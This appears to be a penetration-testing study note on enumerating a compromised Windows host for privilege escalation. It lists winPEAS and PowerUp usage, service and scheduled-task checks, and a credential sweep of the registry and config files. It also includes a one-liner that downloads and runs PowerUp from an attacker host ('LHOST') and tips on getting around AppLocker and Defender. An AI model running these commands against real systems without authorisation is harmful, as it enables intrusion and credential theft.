---
tags: [privesc-windows, tool]
---
# Windows Enumeration (local)

> Systematic survey of a Windows host once you have a shell. Automated tools for coverage, manual commands to
> confirm and to work in constrained shells.
> Related: [[Windows PrivEsc MOC]] · [[File Transfers]] · [[Credential Hunting Windows]]

## Automated first
```cmd
:: winPEAS — the standard. Transfer winPEASx64.exe (→ [[File Transfers]]) and run:
winPEASx64.exe
```
```powershell
# PowerUp — service/registry/DLL misconfigs with built-in exploit functions:
IEX(New-Object Net.WebClient).DownloadString('http://LHOST/PowerUp.ps1'); Invoke-AllChecks
# Seatbelt / SharpUp (compiled) via evil-winrm Invoke-Binary:
Invoke-Binary /opt/SharpUp.exe audit
```
Read winPEAS output the way you read linpeas: red/yellow = probable vector; but skim all of it for creds and
odd services. → [[Windows PrivEsc MOC]]

## Manual baseline — identity & privileges
```cmd
whoami /all                :: user SID, GROUPS, and PRIVILEGES (SeImpersonate!) — read this closely
whoami /priv
net user %username%
net localgroup administrators
net user & net localgroup
```
→ [[Token Impersonation and Potatoes]] if SeImpersonate/SeAssignPrimaryToken present.

## System info (→ patches/exploits)
```cmd
systeminfo
hostname
wmic qfe get HotFixID,InstalledOn     :: installed patches
wmic os get Caption,Version,OSArchitecture
echo %PROCESSOR_ARCHITECTURE%          :: x86 vs x64 (match your payloads/tools!)
```

## Services (a top Windows vector)
```cmd
sc query
wmic service get Name,PathName,StartMode,StartName    :: unquoted paths & who they run as
tasklist /svc
:: check permissions on a service and its binary:
accesschk.exe -uwcqv "Everyone" *          :: services writable by Everyone/Users
accesschk.exe -quvw "C:\Path\service.exe"  :: binary writable?
```
→ [[Service Exploits]]

## Scheduled tasks & autoruns
```cmd
schtasks /query /fo LIST /v | findstr /i "TaskName Run As Task To Run"
:: autoruns / startup:
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
```

## Network — internal services & pivot hints
```cmd
ipconfig /all
netstat -ano | findstr LISTENING       :: services bound to 127.0.0.1 = privesc/pivot
route print
arp -a
```
→ [[Pivoting MOC]]

## Installed software & files of interest
```cmd
wmic product get name,version
dir "C:\Program Files" "C:\Program Files (x86)"
```
Third-party service running as SYSTEM + known CVE = clean privesc. → [[Public Exploit Research]]

## Credential sweep (do this early — Windows hides creds everywhere)
```cmd
cmdkey /list                                   :: saved creds (→ runas /savecred)
reg query HKLM /f password /t REG_SZ /s        :: passwords in registry
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"   :: autologon creds
dir /s /b *.config *.xml *.ini *unattend* *.ps1 2>nul | findstr /i "unattend web config pass"
findstr /si password *.txt *.xml *.config *.ini 2>nul
```
→ [[Credential Hunting Windows]] · [[Password Attacks MOC]]

## AppLocker / constrained-language / AV awareness
```powershell
$ExecutionContext.SessionState.LanguageMode      # FullLanguage vs ConstrainedLanguage
Get-MpComputerStatus | select RealTimeProtectionEnabled   # Defender on?
```
If Constrained Language Mode or AppLocker is blocking you, prefer LOLBins, `Invoke-Binary` in memory, or
signed-binary tricks.

## Pitfalls  #rabbit-hole
- Ignoring `whoami /priv` — SeImpersonate is a one-command SYSTEM and people miss it.
- Wrong architecture payload (x86 tool on x64 host or vice-versa) → silent failure. Check `PROCESSOR_ARCHITECTURE`.
- Not hunting creds because you found a service vector — Windows creds unlock lateral movement too. → [[AD MOC]]
- Running x64 winPEAS in a 32-bit shell (WOW64 redirection hides files) — match bitness.
